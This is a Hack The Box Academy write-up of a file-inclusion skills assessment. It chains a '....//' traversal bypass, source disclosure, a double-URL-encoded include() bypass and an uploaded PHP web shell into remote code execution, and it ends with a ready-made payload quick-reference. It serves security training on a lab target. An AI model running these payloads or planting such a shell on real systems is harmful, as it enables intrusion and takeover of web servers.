---
tags: [htb, lfi, file-inclusion, directory-traversal, filter-bypass, file-upload, rce, nginx]
assessment: HTB File Inclusion — Skills Assessment
type: academy
created: 2026-12-12
---

# File Inclusion Chain: Two Filters, Two Bypasses → RCE

> [!summary] Core idea
> The box has **two** LFI sinks guarded by **two different broken filters**. The first (`image.php`) only *reads* files, so it can't execute code — but it leaks the source of everything, including the second sink. The second (`contact.php`) *includes* files (RCE-capable) but blocks `.` and `/`. The whole assessment is: use the read primitive to discover the execute primitive, then bypass each filter with the specific flaw its source code reveals. **Source disclosure from the weak sink unlocks RCE on the strong one.**

---

## Stage 1 — Recon

Directory fuzzing maps the app (a consulting-site front-end, `nginx/1.22.1`):

```shellsession
p3sta@htb[/htb]$ ffuf -w .../directory-list-2.3-medium.txt -u 'http://SERVER_IP:PORT/FUZZ' -ac
images      [Status: 301]
uploads     [Status: 301]
css         [Status: 301]
api         [Status: 301]
regions     [Status: 301]
```

Pages of interest: an **apply** form (`apply.php` → `api/application.php`, a file upload), a **contact** page (`contact.php`), and an image endpoint referenced everywhere as `/api/image.php?p=<md5-looking-hash>`.

Two early dead ends that shape the whole path:

- **Uploads are not directly executable.** `curl /uploads/shell.gif` → **`403 Forbidden`** from nginx. So dropping a shell and browsing to it won't work — nginx blocks execution/access in `/uploads`.
- **`image.php?p=` takes a hash, not a filename.** Hashing the known logo filenames (`md5("logo.png")`, etc.) and requesting those hashes returns nothing useful. The parameter isn't a plain filename.

---

## Stage 2 — LFI #1: the image endpoint (read-only, non-recursive filter)

Testing `image.php?p=` for traversal directly fails silently:

```shellsession
p3sta@htb[/htb]$ curl -i 'http://SERVER_IP:PORT/api/image.php?p=../../../../etc/passwd'
HTTP/1.1 200 OK
Content-Type: image/jpeg
# ...empty body — the ../ got stripped
```

`200` but empty = a filter is eating `../`. Fuzz the parameter with `LFI-Jhaddix.txt` to find which bypass lands:

```shellsession
p3sta@htb[/htb]$ ffuf -w .../LFI/LFI-Jhaddix.txt:FUZZ -u 'http://SERVER_IP:PORT/api/image.php?p=FUZZ' -ac
....//....//....//....//....//....//....//....//....//....//etc/passwd   [Status: 200, Size: 1041]
...
```

The **`....//` payload works** — the classic **non-recursive filter** bypass. Confirm the read:

```shellsession
p3sta@htb[/htb]$ curl -i 'http://SERVER_IP:PORT/api/image.php?p=....//....//....//....//....//....//....//....//....//....//etc/passwd'
HTTP/1.1 200 OK
Content-Type: image/jpeg

root:x:0:0:root:/root:/bin/bash
...
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
...
```

> [!note] Read, not execute
> `image.php` returns `Content-Type: image/jpeg` and dumps raw file contents — it uses `file_get_contents()`, which **reads but does not execute**. So this sink is a source-disclosure primitive only. Attempts to "run" `flag.txt`, `ls`, etc. through it just return empty (no code execution). Its real value is reading the app's own source.

---

## Stage 3 — Source disclosure turns unknowns into knowns

Using the `....//` read primitive, pull the app source via absolute-ish traversal into the webroot (`/var/www/html`). Three files crack the box open.

**`api/image.php`** — confirms exactly why Stage 2 behaved as it did:

```php
<?php
if (isset($_GET["p"])) {
    $path = "../images/" . str_replace("../", "", $_GET["p"]);
    $contents = file_get_contents($path);
    header("Content-Type: image/jpeg");
    echo $contents;
}
?>
```

- `str_replace("../", "", ...)` run **once** → non-recursive, hence `....//` survives (strips the inner `../`, leaving `../`).
- `file_get_contents()` → read-only, as suspected.

**`api/application.php`** — the upload handler, and the key enabler:

```php
<?php
$ext = end((explode(".", $file_name)));
$target_file = "../uploads/" . md5_file($tmp_name) . "." . $ext;
move_uploaded_file($tmp_name, $target_file);
...
```

- Uploaded files are renamed to **`md5(file_contents).<ext>`** in `/uploads/`.
- The extension is taken from the original name with no whitelist — so a `.php` upload stays `.php`.
- Crucially the filename is **predictable**: it's the md5 of our own file's bytes, which we can compute locally.

**`contact.php`** — the RCE sink:

```php
<?php
$region = "AT";
$danger = false;
if (isset($_GET["region"])) {
    if (str_contains($_GET["region"], ".") || str_contains($_GET["region"], "/")) {
        echo "'region' parameter contains invalid character(s)";
        $danger = true;
    } else {
        $region = urldecode($_GET["region"]);   // <-- decode AFTER the check
    }
}
if (!$danger) {
    include "./regions/" . $region . ".php";    // <-- include() = executes
}
?>
```

This is the prize: an **`include()`** (execute-capable) on user input. It blocks `.` and `/`… but **checks the raw input, then `urldecode()`s it afterwards.** Classic check-before-decode.

---

## Stage 4 — LFI #2: bypass contact.php with double URL-encoding

The filter rejects literal `.` and `/`, but the value it actually includes is the **URL-decoded** version. So **double-encode** the traversal: send `%252E%252E%252F`, which contains no literal `.` or `/` (passes the check), and `urldecode()` turns it into `../`.

- `.` → `%2E` → double-encoded `%252E`
- `/` → `%2F` → double-encoded `%252F`

So `../uploads/<hash>` becomes `%252E%252E%252Fuploads%252F<hash>`, and `include()` builds `./regions/../uploads/<hash>.php` — the `.php` is appended by the sink, which lines up perfectly with our uploaded `.php` file.

---

## Stage 5 — Upload the shell and execute

Write a web shell, note its content md5 (that's its stored filename), and upload it through the apply form:

```shellsession
p3sta@htb[/htb]$ echo -n '<?php system($_REQUEST["cmd"]); ?>' > shell.php
p3sta@htb[/htb]$ md5sum shell.php
e3c3412912c75093112ca39200a59dbe  shell.php

p3sta@htb[/htb]$ curl -s -X POST "http://SERVER_IP:PORT/api/application.php" \
  -F "firstName=hacker" -F "lastName=x" -F "email=a@b.com" \
  -F "notes=" -F "file=@shell.php;type=image/gif"
```

The shell now lives at `/uploads/e3c3412912c75093112ca39200a59dbe.php`. nginx blocks hitting it directly (`403`), **but `contact.php`'s `include()` reaches it** via the double-encoded traversal — and `include()` *executes* it:

```shellsession
p3sta@htb[/htb]$ curl -s "http://SERVER_IP:PORT/contact.php?region=%252E%252E%252Fuploads%252Fe3c3412912c75093112ca39200a59dbe&cmd=id"
...
uid=33(www-data) gid=33(www-data) groups=33(www-data)
...
```

**RCE as `www-data`.** The `&cmd=` rides along because the shell uses `$_REQUEST`.

---

## Stage 6 — Find and read the flag

Enumerate with the shell (don't guess the flag name — it's randomized):

```shellsession
p3sta@htb[/htb]$ curl -s "...&cmd=ls+/"
bin  boot  dev  etc  flag_09ebca.txt  home  ...

p3sta@htb[/htb]$ curl -s "...&cmd=cat+/flag_09ebca.txt"
HTB{<REDACTED>}
```

> [!note] Mind the shell metacharacters
> `cmd=/flag.txt` and `cmd=cat flag_09ebca.txt` (relative, from `/var/www/html`) both came back empty — the flag was at `/`, and the command needed the absolute path with the space URL-encoded as `+`: `cmd=cat+/flag_09ebca.txt`. Enumerate the path, then read with the full path.

---

## The chain in one line

**Recon → `image.php?p=` LFI (read-only, `file_get_contents`) bypassed with `....//` (non-recursive filter) → read app source → source reveals the `md5(content).ext` upload scheme and `contact.php`'s `include()` sink → double-URL-encode (`%252E%252E%252F`) to beat contact.php's check-before-decode filter → upload PHP shell (predictable md5 name) → `include()` it past the nginx `403` → RCE → enumerate → flag.**

---

## Reusable takeaways

- [ ] **Read primitive first, execute primitive second.** `image.php` couldn't run code, but reading source handed over the entire attack surface — the upload naming scheme and the real RCE sink. Same move as the XXE/file-upload writeups.
- [ ] **Two sinks, two filters, two bypasses.** `....//` beats a *non-recursive* `str_replace`; double-encoding beats a *check-before-decode* filter. Match the bypass to the specific flaw the source reveals.
- [ ] **`file_get_contents` reads, `include` executes.** The intro-section function table is the whole strategy: route the shell through the sink that *executes*, use the one that *reads* for recon.
- [ ] **`urldecode()` after a character check = double-encoding bypass.** Send `%25xx`; the filter sees harmless chars, the decode restores the payload.
- [ ] **Predictable upload names are an enabler.** `md5(content)` is computable locally, so you always know your shell's path — no fuzzing the uploads dir needed.
- [ ] **A `403` on the uploads dir isn't game over.** If the file can't be executed directly, find a sink that *includes* it — nginx guarding `/uploads` doesn't stop `include()` from reaching the same file on disk.

## Payload quick-reference

```bash
# 1. image.php LFI (read source) — non-recursive filter bypass
curl -s "http://SERVER_IP:PORT/api/image.php?p=....//....//....//....//....//....//....//....//....//....//var/www/html/contact.php"

# 2. Build + upload shell (stored as md5(content).php in /uploads)
echo -n '<?php system($_REQUEST["cmd"]); ?>' > shell.php
md5=$(md5sum shell.php | awk '{print $1}')
curl -s -X POST "http://SERVER_IP:PORT/api/application.php" \
  -F "firstName=a" -F "lastName=b" -F "email=a@b.com" -F "notes=" \
  -F "file=@shell.php;type=image/gif"

# 3. Execute via contact.php include() — double-encoded traversal bypass
curl -s "http://SERVER_IP:PORT/contact.php?region=%252E%252E%252Fuploads%252F${md5}&cmd=id"

# 4. Flag
curl -s "http://SERVER_IP:PORT/contact.php?region=%252E%252E%252Fuploads%252F${md5}&cmd=ls+/"
curl -s "http://SERVER_IP:PORT/contact.php?region=%252E%252E%252Fuploads%252F${md5}&cmd=cat+/flag_<hash>.txt"
```
